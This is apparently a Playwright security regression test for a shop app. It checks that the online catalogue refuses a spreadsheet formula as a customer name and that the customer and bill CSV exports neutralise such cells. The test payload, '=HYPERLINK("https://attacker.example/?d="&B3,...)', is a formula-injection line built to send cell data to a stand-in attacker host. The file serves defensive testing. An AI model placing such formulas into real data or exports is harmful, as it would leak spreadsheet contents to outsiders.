// S-7 (security review, 25 Oct 2026): CSV formula injection through the online catalogue.
//
// An anonymous visitor places a catalogue order with a spreadsheet formula as the name (and
// city). CatalogueService.placeOrder adds that customer straight away, before any staff
// review. The Customers page's export (BulkImportExportCSV.escapeCsvCell) and the other
// exports (lib/csv.ts escape) quote separators and quote marks, but leave a leading
// = + - @ TAB CR as it is, so Excel or Sheets runs the cell as a formula.
//
// Since 30 Oct 2026 the catalogue refuses a name or city with symbols ("Please use only letters
// and numbers in your shop name" since 2 Nov 2026, as the field is the buyer's shop name; "in your
// name" before), so the formula can't come in that way any more; a customer staff type in (or
// import) can still have one, and the exports must still neutralise it.
//
// Scenario: firm with its catalogue on; signed out on <sub>.localhost, order one product as
//   name  =HYPERLINK("https://attacker.example/?d="&B3,"View invoice")
//   city  @SUM(1+1)
// with a fresh mobile number: refused (400), no "Order sent", and no such customer. Then the
// owner adds that customer through the API, and: Customers -> Export CSV; after a bill on
// credit for them, Bills -> Export to CSV (lib/csv.ts).
//
// Correct behaviour asserted: the catalogue refuses the order, and every exported cell holding
// that name or city is neutralised (does not start with = + - @ TAB or CR, e.g. it is prefixed
// with '). FAIL if the catalogue takes it, or if the raw formula reaches a downloaded file.
import fs from 'node:fs';
import path from 'node:path';
import {
  WEB, hostOrigin, RESULTS, createFirm, createProduct, launch, newContext, signIn, shot, sql, sleep, rand, verdict, run,
} from '../lib.mjs';

const ID = 'S-7';
const NAME = '=HYPERLINK("https://attacker.example/?d="&B3,"View invoice")';
const CITY = '@SUM(1+1)';
const TRIGGER = /^[=+\-@\t\r]/;

/** RFC 4180 parser: rows of unquoted cell values (a leading BOM is dropped). */
function parseCsv(text) {
  const s = text.replace(/^﻿/, '');
  const rows = [];
  let row = [];
  let cell = '';
  let quoted = false;
  for (let i = 0; i < s.length; i++) {
    const ch = s[i];
    if (quoted) {
      if (ch === '"' && s[i + 1] === '"') { cell += '"'; i++; }
      else if (ch === '"') quoted = false;
      else cell += ch;
    } else if (ch === '"' && cell === '') quoted = true;
    else if (ch === ',') { row.push(cell); cell = ''; }
    else if (ch === '\r' && s[i + 1] === '\n') { /* CRLF: the \n ends the row */ }
    else if (ch === '\n') { row.push(cell); rows.push(row); row = []; cell = ''; }
    else cell += ch;
  }
  if (cell !== '' || row.length) { row.push(cell); rows.push(row); }
  return rows;
}

/** Clicks an export button, saves the download under results/, and returns its raw text and the injected cells. */
async function exportVia(page, button, label, match) {
  const [dl] = await Promise.all([page.waitForEvent('download', { timeout: 20000 }), button.click()]);
  const file = path.join(RESULTS, `S-7-${label}.csv`);
  await dl.saveAs(file);
  const raw = fs.readFileSync(file, 'utf8');
  const rows = parseCsv(raw);
  const header = rows[0] ?? [];
  const row = rows.find(match);
  const rawLine = raw.split(/\r?\n/).find((l) => l.includes('HYPERLINK')) ?? null;
  const cells = row
    ? row.map((v, i) => ({ column: header[i], value: v })).filter((c) => c.value.includes('HYPERLINK') || c.value.includes('SUM(1+1)'))
    : [];
  return {
    file,
    suggestedName: dl.suggestedFilename(),
    bom: raw.startsWith('﻿'),
    header,
    rawLine,
    cells: cells.map((c) => ({ ...c, startsWith: JSON.stringify(c.value[0]), runsAsFormula: TRIGGER.test(c.value) })),
    found: !!row,
  };
}

await run(ID, async () => {
  const f = await createFirm('s7');
  const r = rand();
  const tea = await createProduct(f.owner, `Assam Tea S7 ${r}`, 120, 50);
  await f.owner.put('/catalogue/settings', { enabled: true });
  const phone = '9' + String(Math.floor(Math.random() * 1e9)).padStart(9, '0');
  const firmOrigin = hostOrigin(f.subdomain);

  const browser = await launch();
  try {
    // ── 1. Anonymous catalogue order on the firm's own address ──
    const anon = await newContext(browser);
    const page = await anon.newPage();
    await page.goto(firmOrigin + '/');
    await page.getByRole('button', { name: `Add ${tea.name}` }).waitFor({ timeout: 20000 });
    await page.getByRole('button', { name: `Add ${tea.name}` }).click();
    await page.getByRole('button', { name: /Review order/ }).click();
    await page.getByPlaceholder('e.g. Sharma Kirana Store').fill(NAME);
    await page.getByPlaceholder('98765 43210').fill(phone);
    await page.getByLabel('City (optional)').fill(CITY);
    const orderResp = page.waitForResponse((res) => res.request().method() === 'POST' && /\/public\/catalogue\/.+\/orders$/.test(new URL(res.url()).pathname), { timeout: 20000 });
    await page.getByRole('button', { name: 'Send order' }).click();
    const placed = await orderResp;
    const refusal = (await placed.json().catch(() => null))?.error ?? null;
    await page.getByText(refusal ?? 'Please use only letters and numbers').first().waitFor({ timeout: 10000 }).catch(() => {});
    const orderSent = await page.getByRole('heading', { name: 'Order sent' }).count();
    await shot(page, 's-7-order-refused');
    await anon.close();
    // Nobody by that name (or with that mobile) was added.
    const addedByOrder = Number(sql(`SELECT count(*) FROM customers WHERE shop_id = ${f.shopId} AND (name = '${NAME.replace(/'/g, "''")}' OR phone LIKE '%${phone}')`));
    const catalogueRefused = placed.status() === 400 && /only letters and numbers in your (shop )?name/.test(refusal ?? '') && orderSent === 0 && addedByOrder === 0;

    // ── 2. The same customer, typed in by staff ──
    const added = await f.owner.post('/customers', { name: NAME, phone, city: CITY });
    const dbRow = sql(`SELECT c.id, c.name, coalesce(c.city,'') FROM customers c WHERE c.shop_id = ${f.shopId} AND c.id = ${added.id}`);
    const [custId, dbName, dbCity] = dbRow.split('|');

    // ── 3. Owner: Customers -> Export CSV (BulkImportExportCSV) ──
    const ctx = await newContext(browser, { acceptDownloads: true });
    const staff = await ctx.newPage();
    await signIn(staff, f.email, f.password);
    await staff.goto(WEB + '/customers');
    await staff.getByText(NAME, { exact: true }).first().waitFor({ timeout: 20000 });
    await shot(staff, 's-7-customers-page');
    const customersCsv = await exportVia(staff, staff.getByTitle('Export customers as CSV'), 'customers',
      (row) => row.includes(phone));

    // ── 5. The lib/csv.ts exports, once the order is billed on credit ──
    const bill = await f.owner.post('/bills', { customerId: Number(custId), items: [{ productId: tea.id, quantity: 1 }], paidAmount: 0 });
    await staff.goto(WEB + '/bills');
    await staff.getByText(NAME, { exact: true }).first().waitFor({ timeout: 20000 });
    const billsCsv = await exportVia(staff, staff.getByRole('button', { name: 'Export to CSV' }), 'bills',
      (row) => row.includes(bill.billNumber) || row.includes(String(bill.billNumber)));

    await ctx.close();

    const exports = { customers: customersCsv, bills: billsCsv };
    const live = Object.entries(exports).flatMap(([k, e]) => e.cells.filter((c) => c.runsAsFormula).map((c) => `${k}.${c.column}`));
    const missing = Object.entries(exports).filter(([, e]) => !e.found || e.cells.length === 0).map(([k]) => k);

    const details = {
      firm: f.subdomain,
      catalogueOrder: { status: placed.status(), refusal, orderSentShown: orderSent > 0, customersAdded: addedByOrder },
      customer: { id: custId, name: dbName, city: dbCity },
      exports: Object.fromEntries(Object.entries(exports).map(([k, e]) => [k, {
        file: e.file, suggestedName: e.suggestedName, bom: e.bom, rawLine: e.rawLine, cells: e.cells,
      }])),
    };

    if (dbName !== NAME || dbCity !== CITY) {
      verdict(ID, null, `The customer was not stored as typed (name ${JSON.stringify(dbName)}, city ${JSON.stringify(dbCity)}).`, details);
      return;
    }
    if (missing.length) {
      verdict(ID, null, `The injected row was not found in the ${missing.join(', ')} export(s).`, details);
      return;
    }
    const correct = catalogueRefused && live.length === 0;
    verdict(ID, correct,
      correct
        ? 'The catalogue refused the order with a formula as the name ("Please use only letters and numbers in your shop name", no customer added); with the same customer typed in by staff, every exported cell holding the name or city was neutralised (customers, bills, customer dues).'
        : `${catalogueRefused ? '' : `The catalogue order with a formula as the name answered ${placed.status()} (${JSON.stringify(refusal)}; "Order sent" ${orderSent ? 'shown' : 'not shown'}, ${addedByOrder} customer(s) added). `}`
          + `${live.length ? `The downloaded CSVs carry the raw formula: ${live.join(', ')}. Customers row: ${customersCsv.rawLine}` : ''}`,
      details);
  } finally {
    await browser.close();
  }
});
